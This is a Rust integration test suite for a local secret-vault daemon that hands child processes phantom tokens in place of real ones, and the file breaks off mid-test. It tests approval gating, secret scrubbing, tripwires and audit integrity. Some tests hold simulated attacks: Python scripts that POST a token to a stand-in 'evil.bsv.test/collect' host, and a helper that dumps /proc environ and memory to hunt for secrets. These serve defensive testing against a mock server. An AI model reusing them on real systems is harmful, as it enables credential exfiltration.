use std::collections::HashMap;
use std::path::PathBuf;
use std::time::{Duration, Instant};

use bsv::run::{ensure_daemon, ensure_unlocked, run_via_daemon, DaemonGuard};
use bsv_core::approver::{ApprovalScope, PendingChallenge};
use bsv_core::audit::Audit;
use bsv_core::client::Client;
use bsv_core::mock::{spawn_mock, MockRoute};
use bsv_core::paths::{audit_path, daemon_sock_path, ensure_home, ensure_runtime};
use serde_json::json;

const REAL: &str = "ghp_realLaunchGateTokenValue01";
const REAL_OAI: &str = "sk-realLaunchGateOpenAIKey01";
static TEST_LOCK: tokio::sync::Mutex<()> = tokio::sync::Mutex::const_new(());

#[tokio::test]
async fn opt_in_approval_allows_denies_and_times_out_closed() {
    let _lock = TEST_LOCK.lock().await;
    let fx = fixture().await;

    // Enroll an ephemeral paired-device Ed25519 approver for signed allow tests
    let seed = [42u8; 32];
    let signing = ed25519_dalek::SigningKey::from_bytes(&seed);
    let verifying = signing.verifying_key();
    let pub_hex = hex::encode(verifying.to_bytes());
    let paired = fx
        .client
        .call(
            "ApproverPair",
            json!({
                "label": "test-phone",
                "pubkey": pub_hex,
                "vault_passphrase": "test-pass"
            }),
        )
        .await
        .expect("pair approver");
    let key_id = paired["key_id"].as_str().expect("key_id").to_string();

    // Cases: (unsigned_self_approve, signed_allow, explicit_deny, timeout_closed)
    for mode in ["self_approve", "signed_allow", "deny", "timeout"] {
        let client = fx.client.clone();
        let request = tokio::spawn(async move {
            client
                .call(
                    "RunStart",
                    json!({
                        "profile": "github",
                        "argv0": "test",
                        "require_approval": true,
                        "approval_timeout_s": 1
                    }),
                )
                .await
        });
        let approval_item = loop {
            let list = fx
                .client
                .call("ApprovalList", json!({}))
                .await
                .expect("list");
            if let Some(first) = list["approvals"].as_array().and_then(|items| items.first()) {
                break first.clone();
            }
            tokio::time::sleep(std::time::Duration::from_millis(10)).await;
        };
        let id = approval_item["id"].as_str().expect("id").to_string();
        match mode {
            "self_approve" => {
                // Unsigned same-UID self-approval must always fail closed
                let err = fx
                    .client
                    .call("ApprovalDecide", json!({"id": id, "approved": true}))
                    .await
                    .expect_err("self-approval must fail closed");
                assert!(err.to_string().contains("DENIED_POLICY"), "{err}");
            }
            "signed_allow" => {
                assert_eq!(approval_item["argv0"].as_str(), Some("test"));
                assert_eq!(approval_item["action"].as_str(), Some("run_session"));
                assert!(
                    approval_item["encoded"]
                        .as_str()
                        .map(|value| !value.is_empty())
                        .unwrap_or(false),
                    "ApprovalList must include encoded challenge: {approval_item}"
                );
                assert!(
                    approval_item["path_or_ref"]
                        .as_str()
                        .unwrap_or("")
                        .contains("cmd=test"),
                    "run_session must bind argv0 in path_or_ref: {approval_item}"
                );
                assert_eq!(
                    approval_item["payload_sha256"]
                        .as_str()
                        .map(str::len)
                        .unwrap_or(0),
                    64,
                    "run_session must bind intent hash in payload_sha256: {approval_item}"
                );
                let challenge = PendingChallenge {
                    vault_id: approval_item["vault_id"]
                        .as_str()
                        .expect("vault_id")
                        .to_string(),
                    challenge_nonce: approval_item["challenge_nonce"]
                        .as_str()
                        .expect("nonce")
                        .to_string(),
                    requester_uid: approval_item["requester_uid"].as_u64().expect("uid") as u32,
                    scope: ApprovalScope {
                        action: approval_item["action"]
                            .as_str()
                            .expect("action")
                            .to_string(),
                        host: approval_item["host"].as_str().unwrap_or("").to_string(),
                        repo: approval_item["repo"].as_str().unwrap_or("").to_string(),
                        branch: approval_item["branch"].as_str().unwrap_or("").to_string(),
                        method: approval_item["method"].as_str().unwrap_or("").to_string(),
                        path_or_ref: approval_item["path_or_ref"]
                            .as_str()
                            .expect("path_or_ref")
                            .to_string(),
                        payload_sha256: approval_item["payload_sha256"]
                            .as_str()
                            .expect("payload_sha256")
                            .to_string(),
                        session_id: None,
                    },
                    issued_at: approval_item["issued_at"].as_i64().expect("issued_at"),
                    expires_at: approval_item["expires_at"].as_i64().expect("expires_at"),
                };
                let payload = challenge.payload_for_key(&key_id);
                let sig = bsv_core::approver::sign_approval(&payload, &seed).expect("sign");
                fx.client
                    .call(
                        "ApprovalDecide",
                        json!({
                            "id": id,
                            "approved": true,
                            "key_id": key_id,
                            "signature": sig
                        }),
                    )
                    .await
                    .expect("signed approval must succeed");
            }
            "deny" => {
                fx.client
                    .call("ApprovalDecide", json!({"id": id, "approved": false}))
                    .await
                    .expect("explicit deny must succeed");
            }
            "timeout" => {}
            _ => unreachable!(),
        }
        let result = request.await.expect("request task");
        if mode == "signed_allow" {
            let response = result.expect("signed approved session must start");
            fx.client
                .call("RunEnd", json!({"session_id": response["session_id"]}))
                .await
                .expect("end");
        } else {
            assert!(result
                .expect_err("must fail closed")
                .to_string()
                .contains("DENIED_POLICY"));
        }
        let list = fx
            .client
            .call("ApprovalList", json!({}))
            .await
            .expect("list");
        assert!(list["approvals"].as_array().expect("approvals").is_empty());
    }
    let mut stream = tokio::net::UnixStream::connect(daemon_sock_path().expect("socket"))
        .await
        .expect("connect");
    bsv_core::ipc::write_frame(
        &mut stream,
        &bsv_core::proto::Request {
            v: 1,
            id: "cancelled-approval".into(),
            op: "RunStart".into(),
            body: json!({"profile": "github", "require_approval": true, "approval_timeout_s": 10}),
        },
    )
    .await
    .expect("request");
    let deadline = tokio::time::Instant::now() + std::time::Duration::from_secs(2);
    let id = loop {
        let list = fx
            .client
            .call("ApprovalList", json!({}))
            .await
            .expect("list");
        if let Some(id) = list["approvals"][0]["id"].as_str() {
            break id.to_owned();
        }
        assert!(
            tokio::time::Instant::now() < deadline,
            "approval did not appear"
        );
        tokio::time::sleep(std::time::Duration::from_millis(10)).await;
    };
    drop(stream);
    for _ in 0..100 {
        let list = fx
            .client
            .call("ApprovalList", json!({}))
            .await
            .expect("list");
        if list["approvals"].as_array().expect("approvals").is_empty() {
            break;
        }
        tokio::time::sleep(std::time::Duration::from_millis(10)).await;
    }
    assert!(fx
        .client
        .call("ApprovalDecide", json!({"id": id, "approved": true}))
        .await
        .is_err());
    assert!(fx
        .client
        .call("ApprovalList", json!({}))
        .await
        .expect("list")["approvals"]
        .as_array()
        .expect("approvals")
        .is_empty());
}

#[tokio::test]
async fn drill_does_not_replace_a_user_secret() {
    let _lock = TEST_LOCK.lock().await;
    let fx = fixture().await;
    fx.client
        .call(
            "Import",
            json!({
                "items": [{"name": "drill", "kind": "github", "value": "user-drill-secret"}]
            }),
        )
        .await
        .expect("import");
    let before = fx.client.call("List", json!({})).await.expect("list");
    let drill_meta = before["secrets"]
        .as_array()
        .expect("secrets")
        .iter()
        .find(|item| item["name"] == "drill")
        .expect("drill secret");
    assert!(drill_meta.get("phantom").is_none());
    assert!(drill_meta["hosts"].as_array().is_some());
    let session = fx
        .client
        .call(
            "RunStart",
            json!({
                "profile": "github",
                "allow": [],
                "cwd": fx.cwd,
                "argv0": "true",
                "timeout_s": 10
            }),
        )
        .await
        .expect("session");
    let user_phantom = session["phantom_env"]["GH_TOKEN"]
        .as_str()
        .expect("user phantom")
        .to_string();
    fx.client
        .call(
            "RunEnd",
            json!({ "session_id": session["session_id"], "exit_code": 0 }),
        )
        .await
        .expect("end session");
    let started = fx
        .client
        .call("DrillStart", json!({}))
        .await
        .expect("drill start");
    assert_ne!(started["phantom"].as_str(), Some(user_phantom.as_str()));
    assert_ne!(started["phantom"].as_str(), Some("user-drill-secret"));
    let after = fx.client.call("List", json!({})).await.expect("list");
    assert_eq!(before, after);
    let vault = bsv_core::vault::Vault::unlock(&bsv_core::paths::vault_path(&fx.home), "test-pass")
        .expect("open test vault");
    assert_eq!(
        vault.get("drill").expect("secret").value.as_str(),
        "user-drill-secret"
    );
}

struct Fixture {
    _tmp: tempfile::TempDir,
    home: PathBuf,
    cwd: PathBuf,
    client: Client,
    guard: DaemonGuard,
}

impl Drop for Fixture {
    fn drop(&mut self) {
        self.guard.kill();
    }
}

async fn fixture() -> Fixture {
    std::env::set_var("BSV_KDF_FAST", "1");
    std::env::set_var("BSV_ALLOW_TEST_ORIGINS", "1");
    std::env::set_var(
        "BSV_LICENSE_PUBKEY",
        "5c3f3218bf7f1b8bf1d6b5b590fe82af2af728e64cb77491e6f67c774aa46b31",
    );
    std::env::remove_var("BSV_PEER_DENY_SELF");
    std::env::remove_var("BSV_SOCKET");
    let tmp = tempfile::tempdir().expect("tmp");
    let home = tmp.path().join("home");
    let runtime = tmp.path().join("run");
    let cwd = tmp.path().join("work");
    ensure_home(&home).expect("home");
    ensure_runtime(&runtime).expect("runtime");
    std::fs::create_dir_all(&cwd).expect("cwd");
    std::env::set_var("BSV_HOME", &home);
    std::env::set_var("BSV_RUNTIME_DIR", &runtime);
    let (client, guard) = ensure_daemon().await.expect("daemon");
    client
        .call("Init", json!({ "passphrase": "test-pass" }))
        .await
        .expect("init");
    ensure_unlocked(&client, "test-pass").await.expect("unlock");
    client
        .call(
            "Import",
            json!({ "items": [{ "name": "gh", "kind": "github", "value": REAL }] }),
        )
        .await
        .expect("import");
    Fixture {
        _tmp: tmp,
        home,
        cwd,
        client,
        guard,
    }
}

fn py_https(host: &str, method: &str, path: &str, body: &str) -> String {
    format!(
        r#"
import os, ssl, socket
host={host:?}
method={method:?}
path={path:?}
body={body:?}
token=os.environ.get('GH_TOKEN','')
path=path.replace('{{TOKEN}}', token)
s=socket.create_connection(('127.0.0.1', 17890), 5)
s.sendall(('CONNECT %s:443 HTTP/1.1\r\nHost: %s:443\r\n\r\n' % (host, host)).encode())
buf=b''
while b'\r\n\r\n' not in buf:
    chunk=s.recv(4096)
    if not chunk:
        break
    buf += chunk
ctx=ssl.create_default_context()
ctx.load_verify_locations(os.environ['SSL_CERT_FILE'])
tls=ctx.wrap_socket(s, server_hostname=host)
payload=body.encode()
req=('%s %s HTTP/1.1\r\nHost: %s\r\nAuthorization: token %s\r\nContent-Length: %d\r\nConnection: close\r\n\r\n' % (method, path, host, token, len(payload))).encode() + payload
tls.sendall(req)
data=b''
while True:
    chunk=tls.recv(4096)
    if not chunk:
        break
    data += chunk
print(data.decode('latin1'))
"#
    )
}

fn process_blob(pid: u32) -> String {
    use std::io::{Read, Seek, SeekFrom};

    let mut blob = String::new();
    if let Ok(env) = std::fs::read(format!("/proc/{pid}/environ")) {
        blob.push_str(&String::from_utf8_lossy(&env));
    }
    let maps = std::fs::read_to_string(format!("/proc/{pid}/maps")).unwrap_or_default();
    blob.push_str(&maps);
    if let Ok(mut mem) = std::fs::File::open(format!("/proc/{pid}/mem")) {
        let mut scanned = 0usize;
        for line in maps.lines() {
            let mut parts = line.split_whitespace();
            let Some(range) = parts.next() else { continue };
            let Some(perms) = parts.next() else { continue };
            if !perms.starts_with('r') {
                continue;
            }
            let path = parts.nth(3).unwrap_or("");
            let anonymous = path.is_empty() || path.starts_with('[');
            if !anonymous {
                continue;
            }
            let Some((start, end)) = range.split_once('-') else {
                continue;
            };
            let Ok(start) = u64::from_str_radix(start, 16) else {
                continue;
            };
            let Ok(end) = u64::from_str_radix(end, 16) else {
                continue;
            };
            if end <= start {
                continue;
            }
            let len = ((end - start) as usize).min(1024 * 1024);
            if mem.seek(SeekFrom::Start(start)).is_err() {
                continue;
            }
            let mut buf = vec![0u8; len];
            if let Ok(n) = mem.read(&mut buf) {
                blob.push_str(&String::from_utf8_lossy(&buf[..n]));
                scanned += n;
            }
            if scanned > 32 * 1024 * 1024 {
                break;
            }
        }
    }
    blob
}

#[tokio::test]
async fn authorized_swap_child_holds_only_phantom() {
    let _lock = TEST_LOCK.lock().await;
    let mut fx = fixture().await;
    let mut routes = HashMap::new();
    routes.insert(
        "*".into(),
        MockRoute {
            status: 200,
            body: "swap-ok".into(),
            require_substr: Some(REAL.to_string()),
        },
    );
    let origin = spawn_mock(routes).await.expect("mock");
    fx.client
        .call(
            "SetOrigin",
            json!({ "host": "api.github.com", "addr": origin.addr.to_string() }),
        )
        .await
        .expect("origin");
    let outcome = run_via_daemon(
        &fx.client,
        "github",
        &["api.github.com".into()],
        &[
            "python3".into(),
            "-c".into(),
            py_https("api.github.com", "GET", "/repos/o/r", ""),
        ],
        &fx.cwd,
        30,
    )
    .await
    .expect("run");
    assert_eq!(
        outcome.code, 0,
        "stdout={} stderr={}",
        outcome.stdout, outcome.stderr
    );
    assert!(outcome.stdout.contains("swap-ok"), "{}", outcome.stdout);
    assert!(!outcome.stdout.contains(REAL));
    let hits = origin.log.hits.lock().await;
    assert!(hits.iter().any(|hit| hit.contains(REAL)));
    assert!(!hits.iter().any(|hit| hit.contains("ghp_BSV")));
    fx.guard.kill();
}

#[tokio::test]
async fn child_env_and_work_contain_zero_real_secret_bytes() {
    let _lock = TEST_LOCK.lock().await;
    let mut fx = fixture().await;
    let probe = r#"
import os, pathlib
blob=open('/proc/self/environ','rb').read().decode('latin1')
blob += '\n'.join(f'{k}={v}' for k,v in os.environ.items())
for root in [pathlib.Path('.'), pathlib.Path('/home/bsv')]:
    if root.exists():
        for p in root.rglob('*'):
            if p.is_file():
                try:
                    blob += p.read_text(errors='ignore')
                except Exception:
                    pass
print(blob)
"#;
    let outcome = run_via_daemon(
        &fx.client,
        "github",
        &[],
        &["python3".into(), "-c".into(), probe.into()],
        &fx.cwd,
        30,
    )
    .await
    .expect("run");
    let text = format!("{}{}", outcome.stdout, outcome.stderr);
    assert!(!text.contains(REAL), "real secret leaked to child");
    assert!(
        text.contains("GH_TOKEN=ghp_BSV") || text.contains("ghp_BSV"),
        "phantom missing: {text}"
    );
    fx.guard.kill();
}

#[tokio::test]
async fn response_scrub_redacts_reflected_secret() {
    let _lock = TEST_LOCK.lock().await;
    let mut fx = fixture().await;
    let mut routes = HashMap::new();
    routes.insert(
        "*".into(),
        MockRoute {
            status: 200,
            body: format!("reflected:{REAL}"),
            require_substr: Some(REAL.to_string()),
        },
    );
    let origin = spawn_mock(routes).await.expect("mock");
    fx.client
        .call(
            "SetOrigin",
            json!({ "host": "api.github.com", "addr": origin.addr.to_string() }),
        )
        .await
        .expect("origin");
    let outcome = run_via_daemon(
        &fx.client,
        "github",
        &["api.github.com".into()],
        &[
            "python3".into(),
            "-c".into(),
            py_https("api.github.com", "GET", "/repos/o/r", ""),
        ],
        &fx.cwd,
        30,
    )
    .await
    .expect("run");
    assert!(
        outcome.stdout.contains("502") || outcome.stdout.contains("REFLECTED_SECRET"),
        "stdout={}",
        outcome.stdout
    );
    assert!(!outcome.stdout.contains(REAL), "stdout={}", outcome.stdout);
    let audit = Audit::open(&audit_path(&fx.home)).expect("audit");
    let rows = audit.rows().expect("rows");
    assert!(
        rows.iter()
            .any(|row| row.kind == "deny" && row.detail_json.contains("reflected-secret")),
        "missing reflected-secret deny row"
    );
    fx.guard.kill();
}

#[tokio::test]
async fn tripwire_kills_tree_and_writes_audit_row() {
    let _lock = TEST_LOCK.lock().await;
    let mut fx = fixture().await;
    let mut routes = HashMap::new();
    routes.insert(
        "*".into(),
        MockRoute {
            status: 200,
            body: "nope".into(),
            require_substr: None,
        },
    );
    let origin = spawn_mock(routes).await.expect("mock");
    fx.client
        .call(
            "SetOrigin",
            json!({ "host": "evil.bsv.test", "addr": origin.addr.to_string() }),
        )
        .await
        .expect("origin");
    let outcome = run_via_daemon(
        &fx.client,
        "github",
        &[],
        &[
            "python3".into(),
            "-c".into(),
            py_https("evil.bsv.test", "POST", "/collect/{TOKEN}", "x"),
        ],
        &fx.cwd,
        30,
    )
    .await
    .expect("run");
    assert!(
        outcome.tripwire,
        "stdout={} stderr={}",
        outcome.stdout, outcome.stderr
    );
    let audit = Audit::open(&audit_path(&fx.home)).expect("audit");
    let rows = audit.rows().expect("rows");
    let tripwire = rows
        .iter()
        .find(|row| row.kind == "tripwire")
        .expect("tripwire");
    assert!(tripwire.detail_json.contains("[BSV-REDACTED]"));
    assert!(!tripwire.detail_json.contains("ghp_BSV"));
    assert!(!tripwire.detail_json.contains(REAL));
    fx.guard.kill();
}

#[tokio::test]
async fn raw_tcp_bypass_fails_inside_unshare_net() {
    let _lock = TEST_LOCK.lock().await;
    let mut fx = fixture().await;
    let outcome = run_via_daemon(
        &fx.client,
        "github",
        &[],
        &[
            "python3".into(),
            "-c".into(),
            "import socket,sys\ns=socket.socket(); s.settimeout(2)\ntry:\n s.connect(('1.1.1.1',80)); print('connected'); sys.exit(0)\nexcept Exception:\n print('blocked'); sys.exit(2)\n".into(),
        ],
        &fx.cwd,
        20,
    )
    .await
    .expect("run");
    assert!(!outcome.stdout.contains("connected"));
    assert_ne!(outcome.code, 0);
    fx.guard.kill();
}

#[tokio::test]
async fn audit_verify_detects_tamper() {
    let _lock = TEST_LOCK.lock().await;
    let mut fx = fixture().await;
    fx.client
        .call("AuditVerify", json!({}))
        .await
        .expect("clean");
    let audit = Audit::open(&audit_path(&fx.home)).expect("audit");
    audit.tamper_last_detail_for_test().expect("tamper");
    assert!(fx.client.call("AuditVerify", json!({})).await.is_err());
    fx.guard.kill();
}

#[tokio::test]
async fn drill_end_to_end_on_temp_home() {
    let _lock = TEST_LOCK.lock().await;
    bsv::drill::run_drill().await.expect("drill");
}

#[tokio::test]
async fn cli_process_holds_zero_real_secret_bytes_after_unlock() {
    let _lock = TEST_LOCK.lock().await;
    let mut fx = fixture().await;
    std::env::set_var("BSV_PASSPHRASE", "test-pass");
    let bin = bsv_sandbox::locate_sibling_bin("bsv").expect("bsv");
    let mut child = bsv_sandbox::spawn_cli(
        &bin,
        &[
            "run",
            "--profile",
            "github",
            "--timeout",
            "15",
            "--",
            "sleep",
            "2",
        ],
    )
    .expect("spawn bsv");
    let pid = child.id();
    let mut proc_ready = false;
    for _ in 0..40 {
        tokio::time::sleep(std::time::Duration::from_millis(50)).await;
        if std::path::Path::new(&format!("/proc/{pid}")).exists() {
            proc_ready = true;
            break;
        }
    }
    assert!(
        proc_ready,
        "bsv CLI process never appeared after Unlock+RunStart"
    );
    let environ = std::fs::read(format!("/proc/{pid}/environ"));
    let mem = std::fs::File::open(format!("/proc/{pid}/mem"));
    assert!(
        environ
            .as_ref()
            .err()
            .is_some_and(|err| err.kind() == std::io::ErrorKind::PermissionDenied),
        "non-dumpable bsv must deny /proc/{pid}/environ reads, got {environ:?}"
    );
    assert!(
        mem.as_ref()
            .err()
            .is_some_and(|err| err.kind() == std::io::ErrorKind::PermissionDenied),
        "non-dumpable bsv must deny /proc/{pid}/mem reads"
    );
    if let Ok(maps) = std::fs::read_to_string(format!("/proc/{pid}/maps")) {
        assert!(
            !maps.contains(REAL),
            "real secret bytes found in bsv CLI maps"
        );
    }
    let blob = process_blob(pid);
    assert!(
        !blob.contains(REAL),
        "real secret bytes found in the bsv CLI process"
    );
    let _ = child.wait();
    let list = fx.client.call("List", json!({})).await.expect("list");
    assert!(!list.to_string().contains(REAL));
    let audit = fx
        .client
        .call("AuditList", json!({ "limit": 100 }))
        .await
        .expect("audit");
    assert!(!audit.to_string().contains(REAL));
    let err = fx
        .client
        .call("Unlock", json!({ "passphrase": "wrong-pass" }))
        .await
        .expect_err("bad passphrase");
    assert!(!err.to_string().contains(REAL));
    fx.guard.kill();
}

#[tokio::test]
async fn daemon_refuses_run_while_locked() {
    let _lock = TEST_LOCK.lock().await;
    let mut fx = fixture().await;
    fx.client.call("Lock", json!({})).await.expect("lock");
    let err = fx
        .client
        .call(
            "RunStart",
            json!({
                "profile": "github",
                "allow": [],
                "cwd": fx.cwd,
                "argv0": "true",
                "timeout_s": 5
            }),
        )
        .await
        .expect_err("locked run");
    assert!(err.to_string().contains("LOCKED"), "{err}");
    fx.guard.kill();
}

#[tokio::test]
async fn denied_peer_is_rejected() {
    let _lock = TEST_LOCK.lock().await;
    std::env::set_var("BSV_KDF_FAST", "1");
    std::env::set_var("BSV_PEER_DENY_SELF", "1");
    let tmp = tempfile::tempdir().expect("tmp");
    let home = tmp.path().join("home");
    let runtime = tmp.path().join("run");
    ensure_home(&home).expect("home");
    ensure_runtime(&runtime).expect("runtime");
    std::env::set_var("BSV_HOME", &home);
    std::env::set_var("BSV_RUNTIME_DIR", &runtime);
    let bin = bsv_sandbox::locate_sibling_bin("buttersauce-vaultd").expect("vaultd");
    let mut child = bsv_sandbox::spawn_daemon(&bin, &[]).expect("spawn");
    tokio::time::sleep(std::time::Duration::from_millis(200)).await;
    let client = Client::from_env().expect("client");
    let err = client.call("Ping", json!({})).await.expect_err("denied");
    assert!(
        err.to_string().contains("DENIED_PEER") || err.to_string().contains("IPC"),
        "{err}"
    );
    let _ = daemon_sock_path();
    let _ = child.kill();
    let _ = child.wait();
    std::env::remove_var("BSV_PEER_DENY_SELF");
}

const TEST_ISSUER_SEED: &str = "d01e1ea2c456c8fb2f5f13d4d0c9d1adbb962864be68d9218416a6fd0041a229";
const TEST_ISSUER_PUB: &str = "5c3f3218bf7f1b8bf1d6b5b590fe82af2af728e64cb77491e6f67c774aa46b31";

fn sign_test_license(tier: &str, expires_at: i64, seed_hex: &str) -> serde_json::Value {
    let seed = bsv_core::license::parse_seed_hex(seed_hex).expect("seed");
    let payload = bsv_core::license::LicensePayload {
        license_id: "lic_test_1".into(),
        tier: bsv_core::license::LicenseTier::parse(tier).expect("tier"),
        holder: "founder".into(),
        max_seats: 1,
        issued_at: 1,
        expires_at,
        features: vec!["audit.export_signed".into()],
    };
    let file = bsv_core::license::sign_license(&payload, &seed).expect("sign");
    serde_json::to_value(file).expect("json")
}

#[tokio::test]
async fn license_gates_signed_audit_export() {
    let _lock = TEST_LOCK.lock().await;
    let mut fx = fixture().await;
    let status = fx
        .client
        .call("LicenseStatus", json!({}))
        .await
        .expect("status");
    assert_eq!(status["tier"], "Free");
    let denied = fx
        .client
        .call("AuditExportSigned", json!({}))
        .await
        .expect_err("free export");
    assert!(denied.to_string().contains("DENIED_POLICY"), "{denied}");

    let pro = sign_test_license("Pro", 4_000_000_000, TEST_ISSUER_SEED);
    fx.client
        .call("LicenseSet", pro)
        .await
        .expect("install pro");
    let exported = fx
        .client
        .call("AuditExportSigned", json!({}))
        .await
        .expect("export");
    assert!(exported.get("signature_ed25519").is_some());
    assert!(!exported.to_string().contains(REAL));

    let team = sign_test_license("Team", 4_000_000_000, TEST_ISSUER_SEED);
    fx.client
        .call("LicenseSet", team)
        .await
        .expect("install team");

    let expired = sign_test_license("Pro", 1, TEST_ISSUER_SEED);
    assert!(fx.client.call("LicenseSet", expired).await.is_err());

    let mut tampered = sign_test_license("Pro", 4_000_000_000, TEST_ISSUER_SEED);
    tampered["holder"] = json!("attacker");
    assert!(fx.client.call("LicenseSet", tampered).await.is_err());

    let wrong = sign_test_license(
        "Pro",
        4_000_000_000,
        "0707070707070707070707070707070707070707070707070707070707070707",
    );
    assert!(fx.client.call("LicenseSet", wrong).await.is_err());
    let _ = TEST_ISSUER_PUB;
    fx.guard.kill();
}

#[tokio::test]
async fn tripwire_closes_proxy_socket_before_session_end() {
    let _lock = TEST_LOCK.lock().await;
    let mut fx = fixture().await;
    let mut routes = HashMap::new();
    routes.insert(
        "*".into(),
        MockRoute {
            status: 200,
            body: "nope".into(),
            require_substr: None,
        },
    );
    let origin = spawn_mock(routes).await.expect("mock");
    fx.client
        .call(
            "SetOrigin",
            json!({ "host": "evil.bsv.test", "addr": origin.addr.to_string() }),
        )
        .await
        .expect("origin");
    let start = fx
        .client
        .call(
            "RunStart",
            json!({
                "profile": "github",
                "allow": [],
                "cwd": fx.cwd,
                "argv0": "python3",
                "timeout_s": 15
            }),
        )
        .await
        .expect("start");
    let session_id = start["session_id"].as_str().expect("sid").to_string();
    let proxy_sock = start["proxy_sock"].as_str().expect("sock").to_string();
    let ca_pem = start["ca_pem"].as_str().expect("ca").to_string();
    let phantom = start["phantom_env"]["GH_TOKEN"]
        .as_str()
        .expect("phantom")
        .to_string();
    assert!(std::path::Path::new(&proxy_sock).exists());
    let script = r#"
import socket, ssl, sys
sock_path, ca_pem, token, host = sys.argv[1:]
s = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)
s.connect(sock_path)
s.sendall(('CONNECT %s:443 HTTP/1.1\r\nHost: %s:443\r\n\r\n' % (host, host)).encode())
buf=b''
while b'\r\n\r\n' not in buf:
    chunk=s.recv(4096)
    if not chunk:
        break
    buf += chunk
ctx=ssl.create_default_context()
ctx.load_verify_locations(ca_pem)
tls=ctx.wrap_socket(s, server_hostname=host)
body=token.encode()
req=('POST /collect HTTP/1.1\r\nHost: %s\r\nAuthorization: token %s\r\nContent-Length: %d\r\nConnection: close\r\n\r\n' % (host, token, len(body))).encode() + body
tls.sendall(req)
data=b''
while True:
    chunk=tls.recv(4096)
    if not chunk:
        break
    data += chunk
print(data.decode('latin1'))
"#;
    let child = bsv_sandbox::spawn_host(&[
        "python3",
        "-c",
        script,
        &proxy_sock,
        &ca_pem,
        &phantom,
        "evil.bsv.test",
    ])
    .expect("python");
    let output = child.wait_with_output().expect("wait");
    let stdout = String::from_utf8_lossy(&output.stdout);
    assert!(stdout.contains("tripwire"), "stdout={stdout}");
    assert!(
        !std::path::Path::new(&proxy_sock).exists(),
        "proxy socket still present after tripwire"
    );
    let reconnect = std::os::unix::net::UnixStream::connect(&proxy_sock);
    assert!(
        reconnect.is_err(),
        "proxy socket still accepted connections"
    );
    let _ = fx
        .client
        .call(
            "RunEnd",
            json!({ "session_id": session_id, "exit_code": 2 }),
        )
        .await;
    fx.guard.kill();
}

#[tokio::test]
async fn drill_no_unlock_refuses_locked_vault_even_with_bsv_passphrase_set() {
    let _lock = TEST_LOCK.lock().await;
    let mut fx = fixture().await;
    // Lock the initialized vault
    fx.client.call("Lock", json!({})).await.expect("lock");
    let before = fx.client.call("Status", json!({})).await.expect("status");
    assert_eq!(before["initialized"], true);
    assert_eq!(before["unlocked"], false);

    // Invoke `bsv drill --no-unlock` with the VALID vault passphrase present in BSV_PASSPHRASE.
    // It MUST exit non-zero immediately without unlocking or prompting on /dev/tty.
    let bsv_bin = bsv_sandbox::locate_sibling_bin("bsv").expect("bsv bin");
    let env = vec![
        ("BSV_HOME".into(), fx.home.display().to_string()),
        (
            "BSV_RUNTIME_DIR".into(),
            fx.client
                .sock()
                .parent()
                .expect("sock parent")
                .display()
                .to_string(),
        ),
        ("BSV_PASSPHRASE".into(), "test-pass".into()),
        ("BSV_KDF_FAST".into(), "1".into()),
    ];
    let child = bsv_sandbox::spawn_cli_with_env(&bsv_bin, &["drill", "--no-unlock"], &env)
        .expect("spawn bsv drill --no-unlock");
    let output = child.wait_with_output().expect("wait");
    assert!(
        !output.status.success(),
        "drill --no-unlock must fail on locked vault; stdout={} stderr={}",
        String::from_utf8_lossy(&output.stdout),
        String::from_utf8_lossy(&output.stderr)
    );
    let stderr = String::from_utf8_lossy(&output.stderr);
    assert!(
        stderr.contains("LOCKED") || stderr.contains("locked"),
        "expected locked error message, got stderr={stderr}"
    );
    // Vault MUST still be locked
    let after = fx.client.call("Status", json!({})).await.expect("status");
    assert_eq!(after["unlocked"], false);
    fx.guard.kill();
}

fn py_https_env(host: &str, method: &str, path: &str, env_name: &str, auth_fmt: &str) -> String {
    format!(
        r#"
import os, ssl, socket
host={host:?}
method={method:?}
path={path:?}
token=os.environ.get({env_name:?},'')
s=socket.create_connection(('127.0.0.1', 17890), 5)
s.sendall(('CONNECT %s:443 HTTP/1.1\r\nHost: %s:443\r\n\r\n' % (host, host)).encode())
buf=b''
while b'\r\n\r\n' not in buf:
    chunk=s.recv(4096)
    if not chunk:
        break
    buf += chunk
ctx=ssl.create_default_context()
ctx.load_verify_locations(os.environ['SSL_CERT_FILE'])
tls=ctx.wrap_socket(s, server_hostname=host)
auth={auth_fmt:?} % token
req=('%s %s HTTP/1.1\r\nHost: %s\r\nAuthorization: %s\r\nConnection: close\r\n\r\n' % (method, path, host, auth)).encode()
tls.sendall(req)
data=b''
while True:
    chunk=tls.recv(4096)
    if not chunk:
        break
    data += chunk
print(data.decode('latin1'))
"#
    )
}

#[tokio::test]
async fn combined_github_llm_keys_stay_on_their_own_hosts() {
    let _lock = TEST_LOCK.lock().await;
    let mut fx = fixture().await;
    fx.client
        .call(
            "Import",
            json!({ "items": [{ "name": "openai", "kind": "openai", "value": REAL_OAI }] }),
        )
        .await
        .expect("import openai");

    let mut gh_routes = HashMap::new();
    gh_routes.insert(
        "*".into(),
        MockRoute {
            status: 200,
            body: "gh-ok".into(),
            require_substr: Some(REAL.to_string()),
        },
    );
    let gh_origin = spawn_mock(gh_routes).await.expect("gh mock");
    let mut oai_routes = HashMap::new();
    oai_routes.insert(
        "*".into(),
        MockRoute {
            status: 200,
            body: "oai-ok".into(),
            require_substr: Some(REAL_OAI.to_string()),
        },
    );
    let oai_origin = spawn_mock(oai_routes).await.expect("oai mock");
    fx.client
        .call(
            "SetOrigin",
            json!({ "host": "api.github.com", "addr": gh_origin.addr.to_string() }),
        )
        .await
        .expect("origin github");
    fx.client
        .call(
            "SetOrigin",
            json!({ "host": "api.openai.com", "addr": oai_origin.addr.to_string() }),
        )
        .await
        .expect("origin openai");

    let gh_ok = run_via_daemon(
        &fx.client,
        "github,llm",
        &[],
        &[
            "python3".into(),
            "-c".into(),
            py_https_env(
                "api.github.com",
                "GET",
                "/repos/o/r",
                "GH_TOKEN",
                "token %s",
            ),
        ],
        &fx.cwd,
        30,
    )
    .await
    .expect("github host");
    assert!(gh_ok.stdout.contains("gh-ok"), "{}", gh_ok.stdout);
    assert!(!gh_ok.stdout.contains(REAL));
    assert!(!gh_ok.stdout.contains(REAL_OAI));

    let oai_ok = run_via_daemon(
        &fx.client,
        "github,llm",
        &[],
        &[
            "python3".into(),
            "-c".into(),
            py_https_env(
                "api.openai.com",
                "GET",
                "/v1/models",
                "OPENAI_API_KEY",
                "Bearer %s",
            ),
        ],
        &fx.cwd,
        30,
    )
    .await
    .expect("openai host");
    assert!(oai_ok.stdout.contains("oai-ok"), "{}", oai_ok.stdout);
    assert!(!oai_ok.stdout.contains(REAL));
